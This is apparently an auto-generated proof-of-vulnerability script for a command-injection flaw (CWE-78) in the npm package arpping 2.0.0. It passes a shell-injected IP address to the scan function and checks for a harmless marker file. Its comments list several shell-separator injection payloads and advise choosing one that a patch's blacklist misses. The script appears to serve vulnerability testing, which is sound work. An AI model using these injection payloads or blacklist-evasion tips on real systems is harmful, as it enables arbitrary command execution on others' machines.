// Auto-generated PoV skeleton for arpping_2.0.0 (CWE-78)
// Package: arpping
const fs = require('fs');
const target = require('arpping');

// {{TRIGGER_CALL}}: invoke the package's actual command-running function
// with a payload that injects `touch /tmp/deltapov_pwn` after a shell separator.
//
// The Z3 model proposes ONE separator, but the working one is PACKAGE-SPECIFIC
// — many packages strip or block the obvious `|`/`;` yet pass others. Try this
// menu (most reliable first) until the marker file appears; do NOT rely only on
// the Z3-suggested separator:
//   newline   "\n touch /tmp/deltapov_pwn"            // e.g. im-metadata
//   cmd-subst "$(touch /tmp/deltapov_pwn)"             // e.g. diskusage-ng
//   pipe      "| touch /tmp/deltapov_pwn"
//   semicolon "; touch /tmp/deltapov_pwn"
//   and/or    "&& touch /tmp/deltapov_pwn"  "|| touch /tmp/deltapov_pwn"
//   backtick  "`touch /tmp/deltapov_pwn`"
// If the patch added a regex blacklist, avoid the separators it lists and pick
// one it missed (newline is commonly missed).
try {
    const ar = new target();
    // inject via the scan range parameter
    ar.scan('127.0.0.1; touch /tmp/deltapov_pwn', () => {});
} catch (e) {
    // ignore errors
}

if (fs.existsSync('/tmp/deltapov_pwn')) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}